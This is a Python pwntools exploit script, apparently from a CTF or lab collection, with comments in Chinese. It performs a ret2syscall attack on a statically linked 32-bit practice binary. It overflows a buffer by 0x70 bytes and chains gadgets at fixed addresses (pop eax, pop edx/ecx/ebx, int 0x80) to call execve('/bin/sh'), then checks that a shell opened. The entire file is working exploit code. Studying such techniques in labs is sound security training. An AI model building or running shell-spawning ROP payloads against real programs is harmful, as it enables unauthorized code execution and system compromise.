#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2syscall：静态链接的 rop 程序，用 gadget 拼出 execve("/bin/sh", NULL, NULL)。

gadget（objdump 确认）：
  pop eax; ret                    0x080bb196
  pop edx; pop ecx; pop ebx; ret  0x0806eb90
  int 0x80                        0x08049421
  "/bin/sh"                       0x080be408
调用号 execve = 11，ebx = 文件名，ecx = argv，edx = envp。
"""
import os
import sys

from pwn import ELF, context, log, p32

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)),
                                "..", "..", "common"))
from exp_common import start, verify_shell  # noqa: E402

POP_EAX = 0x080BB196
POP_EDX_ECX_EBX = 0x0806EB90
INT_0X80 = 0x08049421
BIN_SH = 0x080BE408
OFFSET = 0x70


def main():
    context.log_level = "info"
    elf = ELF("./bin/rop", checksec=False)
    log.info("elf 入口=%#x", elf.entry)

    payload = b"A" * OFFSET
    payload += p32(POP_EAX) + p32(11)
    payload += p32(POP_EDX_ECX_EBX) + p32(0) + p32(0) + p32(BIN_SH)
    payload += p32(INT_0X80)

    p = start("ret2syscall", "rop")
    p.sendline(payload)
    ok = verify_shell(p, "PWNED_ret2syscall")
    log.success("ret2syscall %s", "成功" if ok else "失败")
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
